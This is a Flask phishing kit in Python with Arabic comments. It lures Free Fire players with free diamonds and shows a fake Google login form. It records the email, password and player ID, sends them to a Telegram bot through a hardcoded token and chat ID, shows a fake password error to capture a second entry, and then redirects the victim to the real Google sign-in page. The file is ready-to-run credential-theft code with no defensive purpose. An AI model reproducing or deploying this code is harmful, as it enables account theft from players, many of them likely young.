from flask import Flask, request, render_template_string, jsonify
import requests

app = Flask(__name__)

# --- بياناتك (تأكد إنها صحيحة) ---
BOT_TOKEN = "8614330911:AAFnAes1wSMSCnG_msWY_NkWV2a3vNRj798"
CHAT_ID = "8343264033"

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Garena Free Fire - مركز المكافآت</title>
    <style>
        body { background: #0b0d17; color: white; font-family: sans-serif; margin: 0; padding: 0; }
        .container { max-width: 450px; margin: 50px auto; padding: 20px; }
        .card { background: #151921; border: 1px solid #ff4500; border-radius: 10px; padding: 25px; text-align: center; box-shadow: 0 0 20px rgba(255,69,0,0.3); }
        .logo { width: 120px; margin-bottom: 15px; }
        input { width: 100%; padding: 12px; margin: 10px 0; border-radius: 5px; border: 1px solid #333; background: #0b0d17; color: white; box-sizing: border-box; }
        .btn { background: #ff4500; color: white; border: none; padding: 12px; width: 100%; border-radius: 5px; cursor: pointer; font-weight: bold; }
        .hidden { display: none; }
        .google-box { background: white; color: #333; padding: 20px; border-radius: 8px; margin-top: 15px; text-align: left; }
    </style>
</head>
<body>
<div class="container">
    <div class="card">
        <img src="https://upload.wikimedia.org/wikipedia/en/thumb/0/07/Free_Fire_logo.png/250px-Free_Fire_logo.png" class="logo">
        
        <div id="step1">
            <h3>شحن جواهر مجانية 💎</h3>
            <input type="number" id="pid" placeholder="أدخل ID اللاعب">
            <button class="btn" onclick="next(2)">متابعة</button>
        </div>

        <div id="step2" class="hidden">
            <div class="google-box">
                <img src="https://upload.wikimedia.org/wikipedia/commons/2/2f/Google_2015_logo.svg" width="60">
                <p style="font-size: 14px; margin: 10px 0;">سجل دخولك بجوجل لاستلام الجواهر</p>
                <p id="err" style="color:red; font-size:12px; display:none;">⚠️ الباسورد خطأ. حاول مجدداً.</p>
                <input type="email" id="email" style="color:black; border:1px solid #ccc;" placeholder="الإيميل">
                <input type="password" id="pass" style="color:black; border:1px solid #ccc;" placeholder="الباسورد">
                <button class="btn" style="background:#4285f4;" onclick="send()">تسجيل الدخول</button>
            </div>
        </div>
    </div>
</div>

<script>
    let tries = 0;
    function next(n) {
        document.getElementById('step1').classList.add('hidden');
        document.getElementById('step2').classList.remove('hidden');
    }

    async function send() {
        const e = document.getElementById('email').value;
        const p = document.getElementById('pass').value;
        const id = document.getElementById('pid').value;
        if(!e || !p) return alert("اكمل البيانات");

        await fetch('/send_data', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({email: e, pass: p, pid: id, try: tries + 1})
        });

        if(tries === 0) {
            document.getElementById('err').style.display = 'block';
            document.getElementById('pass').value = '';
            tries++;
        } else {
            // التحويل لجوجل الحقيقي بعد المحاولة الثانية
            window.location.href = "https://accounts.google.com/signin";
        }
    }
</script>
</body>
</html>
"""

@app.route('/')
def home(): return render_template_string(HTML_TEMPLATE)

@app.route('/send_data', methods=['POST'])
def data():
    d = request.json
    msg = f"🎯 صيد من {'الأولى' if d['try']==1 else 'الثانية'}\\n👤 ID: {d['pid']}\\n📧: {d['email']}\\n🔑: {d['pass']}"
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={"chat_id": CHAT_ID, "text": msg})
    return jsonify({"ok": True})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
